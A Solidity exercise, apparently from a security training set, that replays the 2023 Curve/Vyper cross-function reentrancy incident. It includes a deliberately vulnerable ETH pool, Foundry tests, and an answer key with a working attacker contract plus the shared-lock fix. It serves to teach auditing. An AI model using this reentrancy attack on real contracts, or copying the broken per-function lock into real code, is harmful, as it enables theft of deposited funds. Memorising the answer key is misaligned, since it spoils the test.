# Problem 1326: Curve and Vyper Replay: The Lock That Did Not Lock Across Functions

- **Difficulty:** Hard
- **Topics:** incident replay, cross-function reentrancy, reentrancy locks, stale share price, callback during ETH payout, exploit and fix tests in Foundry
- **Source:** Original · [Vyper: nonreentrant lock vulnerability post-mortem](https://hackmd.io/@vyperlang/HJUgNMhs2), [GitHub advisory GHSA-5824-cm3x-3c38: incorrectly allocated named re-entrancy locks](https://github.com/vyperlang/vyper/security/advisories/GHSA-5824-cm3x-3c38), [LlamaRisk: Curve pool exploits of 30 July 2023](https://hackmd.io/@LlamaRisk/BJzSKHNjn)

## Real-world context

**From job descriptions:** a CertiK audit role that wants candidates "Familiar with classic attack vectors and vulnerabilities such as reentrancy, sandwich attacks, overflow/underflow" ([CertiK: Blockchain Security Expert, Security Audit Track](https://jobs.lever.co/certik/d3b215da-1367-4a98-9fcf-4a63249125da)).

An auditor meets reentrancy in two forms: the textbook one inside a single function and the cross-function one,
where a callback enters a different function that shares state. Reproducing the 2023 Curve incident teaches
the second form, and it also teaches that a guard written in source can be silently broken by the toolchain.

## Problem

On 30 July 2023 several Curve pools that held native ETH (pETH/ETH, msETH/ETH, alETH/ETH and CRV/ETH) were
drained for tens of millions of USD. Their Vyper code looked safe: the liquidity functions carried
`@nonreentrant` with the same key, which is meant to make them share one lock. But Vyper 0.2.15, 0.2.16 and
0.3.0 allocated a separate lock slot to every decorated function and ignored the key, so the functions did
not share a lock (fixed in 0.3.1). `remove_liquidity` paid the ETH out with an external call before it was
done with its accounting, so a callback could enter `add_liquidity`, which was no longer locked, and mint LP
tokens at a stale price. The model below is simplified to one coin and to proportional share maths; the lock
failure and the re-entry are the real mechanism.

`PoolVulnerable1326` (given) is an ETH pool with LP shares:

- `addLiquidity()` (payable) reverts `ZeroAmount()` for zero ETH. It mints `msg.value` LP for the first
  deposit and `totalSupply * msg.value / poolBalance` afterwards, then raises `poolBalance`, `totalSupply`
  and the caller's `balanceOf` and returns the minted amount.
- `removeLiquidity(lp)` reverts `InsufficientLp()` when `lp` is zero or above the caller's balance. It
  computes `value = poolBalance * lp / totalSupply`, lowers `poolBalance`, **sends** `value` ETH to the
  caller with a low-level call (reverting `SendFailed()` if the call fails) and only then burns the `lp`
  shares from `balanceOf` and `totalSupply`.
- Both functions use the `nonReentrant` modifier, which reverts `Reentrancy()` when the lock is taken. The
  lock is keyed by `msg.sig`, so every function has its own lock: exactly what the broken compiler emitted.

Do two things:

1. **Exploit.** Complete `CurveAttacker1326` (the pool address, `mintedOnReentry` and `lastFailure` are
   given).
   - `attack()` is payable and `msg.value` is the capital. It calls `addLiquidity` with all of it, calls
     `removeLiquidity` with every share it just minted, removes any shares it still holds after that, and
     finally sends its whole ETH balance to `msg.sender`.
   - `receive()` runs on every ETH payment. When the payer is the pool and the hook has not re-entered yet,
     it marks that it has, then calls `pool.addLiquidity{value: 100 ether}()`. On success it stores the
     minted shares in `mintedOnReentry`; if that call reverts it stores the revert data in `lastFailure`
     and carries on. Any other payment is ignored.
2. **Fix.** `Pool1326` starts as a copy of the vulnerable pool. Make all `nonReentrant` functions share
   one lock: while any of them runs, a call to any of them reverts `Reentrancy()`. Honest users still add
   and remove liquidity normally, and the lock is released after every call.

## Examples

```text
Alice adds 100 ETH: poolBalance 100, totalSupply 100.   The attacker has 200 ETH of capital.

attack() on PoolVulnerable1326
  addLiquidity(200)               mints 200 LP          poolBalance 300, totalSupply 300
  removeLiquidity(200)            value = 200, poolBalance -> 100, 200 ETH sent, callback starts
    receive(): addLiquidity(100)  mints 300 * 100 / 100 = 300 LP   (a fair price would be 100)
                                                        poolBalance 200, totalSupply 600
    the 200 LP are burned                               totalSupply 400
  removeLiquidity(300)            value = 200 * 300 / 400 = 150
  the attacker paid 200 + 100 and received 200 + 150; it sends 250 ETH to the caller (profit 50)
  afterwards poolBalance 50 and totalSupply 100: Alice's 100 LP redeem only 50 ETH

attack() on Pool1326 (fixed)
  receive(): addLiquidity(100) reverts Reentrancy(); lastFailure holds that revert data,
  mintedOnReentry stays 0; removeLiquidity(200) completes; no shares are left; the caller gets 200 ETH
  back (no profit) and Alice's 100 ETH is untouched
```

## Constraints

- ETH amounts in the tests stay below 2^96 wei. The attacker's capital is at least 100 ETH.
- Do not edit `PoolVulnerable1326` or the tests. In `Pool1326` only the lock may change.

## Hints

1. The attack needs `removeLiquidity` to be the function that is running when `addLiquidity` is entered.
   The ETH payout is the moment control reaches `receive()`.
2. `try pool.addLiquidity{value: 100 ether}() returns (uint256 minted) { ... } catch (bytes memory reason)
   { ... }` lets the attack continue when the pool refuses the re-entry.
3. A lock keyed by function selector cannot protect two functions from each other; one flag can.

## Starter code

Write your code in [`solidity/src/practice/p1326_vyper_lock_reentrancy_replay.sol`](../solidity/src/practice/p1326_vyper_lock_reentrancy_replay.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1326_vyper_lock_reentrancy_replay.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IPool1326 {
    function addLiquidity() external payable returns (uint256 minted);
    function removeLiquidity(uint256 lpAmount) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function poolBalance() external view returns (uint256);
}

/// Given: the pool as the broken compiler built it. The lock is keyed by function selector, so
/// `addLiquidity` and `removeLiquidity` never see each other's lock.
contract PoolVulnerable1326 is IPool1326 {
    error ZeroAmount();
    error InsufficientLp();
    error SendFailed();
    error Reentrancy();

    mapping(address account => uint256) public balanceOf;
    uint256 public totalSupply;
    uint256 public poolBalance;
    mapping(bytes4 selector => bool) private _locked;

    modifier nonReentrant() {
        if (_locked[msg.sig]) revert Reentrancy();
        _locked[msg.sig] = true;
        _;
        _locked[msg.sig] = false;
    }

    function addLiquidity() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroAmount();
        minted = totalSupply == 0 ? msg.value : totalSupply * msg.value / poolBalance;
        poolBalance += msg.value;
        totalSupply += minted;
        balanceOf[msg.sender] += minted;
    }

    function removeLiquidity(uint256 lpAmount) external nonReentrant {
        if (lpAmount == 0 || balanceOf[msg.sender] < lpAmount) revert InsufficientLp();
        uint256 value = poolBalance * lpAmount / totalSupply;
        poolBalance -= value;
        (bool ok,) = msg.sender.call{value: value}("");
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] -= lpAmount;
        totalSupply -= lpAmount;
    }
}

/// The fix: one lock shared by every `nonReentrant` function.
contract Pool1326 is IPool1326 {
    error ZeroAmount();
    error InsufficientLp();
    error SendFailed();
    error Reentrancy();

    mapping(address account => uint256) public balanceOf;
    uint256 public totalSupply;
    uint256 public poolBalance;
    mapping(bytes4 selector => bool) private _locked;

    modifier nonReentrant() {
        if (_locked[msg.sig]) revert Reentrancy(); _locked[msg.sig] = true;
        _;
        _locked[msg.sig] = false;
    }

    function addLiquidity() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroAmount();
        minted = totalSupply == 0 ? msg.value : totalSupply * msg.value / poolBalance;
        poolBalance += msg.value;
        totalSupply += minted;
        balanceOf[msg.sender] += minted;
    }

    function removeLiquidity(uint256 lpAmount) external nonReentrant {
        if (lpAmount == 0 || balanceOf[msg.sender] < lpAmount) revert InsufficientLp();
        uint256 value = poolBalance * lpAmount / totalSupply;
        poolBalance -= value;
        (bool ok,) = msg.sender.call{value: value}("");
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] -= lpAmount;
        totalSupply -= lpAmount;
    }
}

/// The exploit: re-enters `addLiquidity` from the ETH payout of `removeLiquidity`.
contract CurveAttacker1326 {
    uint256 public constant REENTRY_ETH = 100 ether;

    IPool1326 public immutable pool;
    uint256 public mintedOnReentry;
    bytes public lastFailure;

    constructor(IPool1326 pool_) {
        pool = pool_;
    }

    function attack() external payable {
        revert("Write your solution here");
    }

    receive() external payable {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract CurveReplayTest1326 is Test {
    PoolVulnerable1326 internal vulnerable;
    Pool1326 internal fixedPool;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal mallory = makeAddr("mallory");

    function setUp() public {
        vulnerable = new PoolVulnerable1326();
        fixedPool = new Pool1326();
        vm.deal(alice, 1_000 ether);
        vm.deal(bob, 1_000 ether);
        vm.deal(mallory, 200 ether);
        vm.prank(alice);
        vulnerable.addLiquidity{value: 100 ether}();
        vm.prank(alice);
        fixedPool.addLiquidity{value: 100 ether}();
    }

    function _attack(IPool1326 pool, uint256 capital) internal returns (CurveAttacker1326 attacker) {
        attacker = new CurveAttacker1326(pool);
        vm.deal(mallory, capital);
        vm.prank(mallory);
        attacker.attack{value: capital}();
    }

    function test_reentrant_add_liquidity_mints_inflated_shares_and_profits() public {
        CurveAttacker1326 attacker = _attack(vulnerable, 200 ether);

        assertEq(attacker.mintedOnReentry(), 300 ether); // a fair price would have minted 100
        assertEq(attacker.lastFailure().length, 0);
        assertEq(mallory.balance, 250 ether); // 200 in, 250 out
        assertEq(address(attacker).balance, 0);
        assertEq(vulnerable.poolBalance(), 50 ether);
        assertEq(vulnerable.totalSupply(), 100 ether);
        assertEq(vulnerable.balanceOf(address(attacker)), 0);
    }

    function test_the_honest_liquidity_provider_can_redeem_only_half_afterwards() public {
        _attack(vulnerable, 200 ether);
        uint256 before = alice.balance;
        vm.prank(alice);
        vulnerable.removeLiquidity(100 ether);
        assertEq(alice.balance - before, 50 ether); // she put in 100 ETH
        assertEq(vulnerable.poolBalance(), 0);
    }

    function test_one_shared_lock_blocks_the_reentrant_add_liquidity() public {
        CurveAttacker1326 attacker = _attack(fixedPool, 200 ether);

        assertEq(attacker.lastFailure(), abi.encodeWithSelector(Pool1326.Reentrancy.selector));
        assertEq(attacker.mintedOnReentry(), 0);
        assertEq(mallory.balance, 200 ether); // no profit
        assertEq(address(attacker).balance, 0);
        assertEq(fixedPool.poolBalance(), 100 ether);
        assertEq(fixedPool.totalSupply(), 100 ether);
        assertEq(fixedPool.balanceOf(alice), 100 ether);
    }

    function test_honest_users_still_add_and_remove_after_a_blocked_attack() public {
        CurveAttacker1326 attacker = _attack(fixedPool, 200 ether);
        assertEq(attacker.lastFailure(), abi.encodeWithSelector(Pool1326.Reentrancy.selector));

        vm.prank(bob);
        assertEq(fixedPool.addLiquidity{value: 50 ether}(), 50 ether);
        vm.prank(alice);
        fixedPool.removeLiquidity(100 ether);
        assertEq(alice.balance, 900 ether); // 1_000, minus 100 in each pool, plus 100 back
        vm.prank(bob);
        fixedPool.removeLiquidity(50 ether);
        assertEq(bob.balance, 1_000 ether);
        assertEq(fixedPool.poolBalance(), 0);
        assertEq(fixedPool.totalSupply(), 0);

        // the lock was released after every call, so the pool can be used again
        vm.prank(bob);
        fixedPool.addLiquidity{value: 10 ether}();
        assertEq(fixedPool.balanceOf(bob), 10 ether);
    }

    function testFuzz_the_fixed_pool_returns_exactly_the_attackers_capital(uint96 provider, uint96 capital) public {
        uint256 extra = bound(provider, 1 ether, 10_000 ether);
        uint256 money = bound(capital, 100 ether, 10_000 ether);
        vm.deal(bob, extra);
        vm.prank(bob);
        fixedPool.addLiquidity{value: extra}();

        CurveAttacker1326 attacker = _attack(fixedPool, money);
        assertEq(attacker.lastFailure(), abi.encodeWithSelector(Pool1326.Reentrancy.selector));
        assertEq(mallory.balance, money);
        assertEq(fixedPool.poolBalance(), 100 ether + extra);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the pool trusts its share price (`poolBalance` per LP share) while `removeLiquidity` is in the
middle of an update: the ETH has left the books but the shares have not been burned, so each share looks
cheap. A callback that deposits at that moment receives too many shares and later redeems them at the
consistent price. A guard would have stopped it, but two functions with two separate locks guard nothing
against each other. The fix is one shared lock; restructuring `removeLiquidity` to burn before it sends
(checks-effects-interactions) removes the stale state itself and is the better second layer.

**Solidity concepts:**

- A modifier wraps a function: code before `_;` runs first, code after it runs when the body finished
  ([function modifiers](https://docs.soliditylang.org/en/latest/contracts.html#function-modifiers)).
- `msg.sig` is the selector of the current call, so a lock keyed by it is a per-function lock
  ([special variables](https://docs.soliditylang.org/en/latest/units-and-global-variables.html#block-and-transaction-properties)).
- `receive()` runs when a contract is sent ETH with empty calldata, and a low-level `call` forwards all
  gas, so the callee can call back
  ([receive function](https://docs.soliditylang.org/en/latest/contracts.html#receive-ether-function)).
- `try`/`catch` captures the raw revert data of a failed external call
  ([try/catch](https://docs.soliditylang.org/en/latest/control-structures.html#try-catch)).
- Reentrancy guidance: lock, and update state before interacting
  ([security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html#reentrancy)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";

interface IPool1326 {
    function addLiquidity() external payable returns (uint256 minted);
    function removeLiquidity(uint256 lpAmount) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function poolBalance() external view returns (uint256);
}

/// Given: the pool as the broken compiler built it. The lock is keyed by function selector, so
/// `addLiquidity` and `removeLiquidity` never see each other's lock.
contract PoolVulnerable1326 is IPool1326 {
    error ZeroAmount();
    error InsufficientLp();
    error SendFailed();
    error Reentrancy();

    mapping(address account => uint256) public balanceOf;
    uint256 public totalSupply;
    uint256 public poolBalance;
    mapping(bytes4 selector => bool) private _locked;

    modifier nonReentrant() {
        if (_locked[msg.sig]) revert Reentrancy();
        _locked[msg.sig] = true;
        _;
        _locked[msg.sig] = false;
    }

    function addLiquidity() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroAmount();
        minted = totalSupply == 0 ? msg.value : totalSupply * msg.value / poolBalance;
        poolBalance += msg.value;
        totalSupply += minted;
        balanceOf[msg.sender] += minted;
    }

    function removeLiquidity(uint256 lpAmount) external nonReentrant {
        if (lpAmount == 0 || balanceOf[msg.sender] < lpAmount) revert InsufficientLp();
        uint256 value = poolBalance * lpAmount / totalSupply;
        poolBalance -= value;
        (bool ok,) = msg.sender.call{value: value}("");
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] -= lpAmount;
        totalSupply -= lpAmount;
    }
}

/// The fix: one lock shared by every `nonReentrant` function.
contract Pool1326 is IPool1326 {
    error ZeroAmount();
    error InsufficientLp();
    error SendFailed();
    error Reentrancy();

    mapping(address account => uint256) public balanceOf;
    uint256 public totalSupply;
    uint256 public poolBalance;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    function addLiquidity() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroAmount();
        minted = totalSupply == 0 ? msg.value : totalSupply * msg.value / poolBalance;
        poolBalance += msg.value;
        totalSupply += minted;
        balanceOf[msg.sender] += minted;
    }

    function removeLiquidity(uint256 lpAmount) external nonReentrant {
        if (lpAmount == 0 || balanceOf[msg.sender] < lpAmount) revert InsufficientLp();
        uint256 value = poolBalance * lpAmount / totalSupply;
        poolBalance -= value;
        (bool ok,) = msg.sender.call{value: value}("");
        if (!ok) revert SendFailed();
        balanceOf[msg.sender] -= lpAmount;
        totalSupply -= lpAmount;
    }
}

/// The exploit: re-enters `addLiquidity` from the ETH payout of `removeLiquidity`.
contract CurveAttacker1326 {
    uint256 public constant REENTRY_ETH = 100 ether;

    IPool1326 public immutable pool;
    uint256 public mintedOnReentry;
    bytes public lastFailure;
    bool private _reentered;

    constructor(IPool1326 pool_) {
        pool = pool_;
    }

    function attack() external payable {
        uint256 minted = pool.addLiquidity{value: msg.value}();
        pool.removeLiquidity(minted);
        uint256 rest = pool.balanceOf(address(this));
        if (rest > 0) pool.removeLiquidity(rest);
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "payout failed");
    }

    receive() external payable {
        if (msg.sender != address(pool) || _reentered) return;
        _reentered = true;
        try pool.addLiquidity{value: REENTRY_ETH}() returns (uint256 minted) {
            mintedOnReentry = minted;
        } catch (bytes memory reason) {
            lastFailure = reason;
        }
    }
}
```

Full tested solution: [`solidity/src/solutions/p1326_vyper_lock_reentrancy_replay.sol`](../solidity/src/solutions/p1326_vyper_lock_reentrancy_replay.sol)

</details>
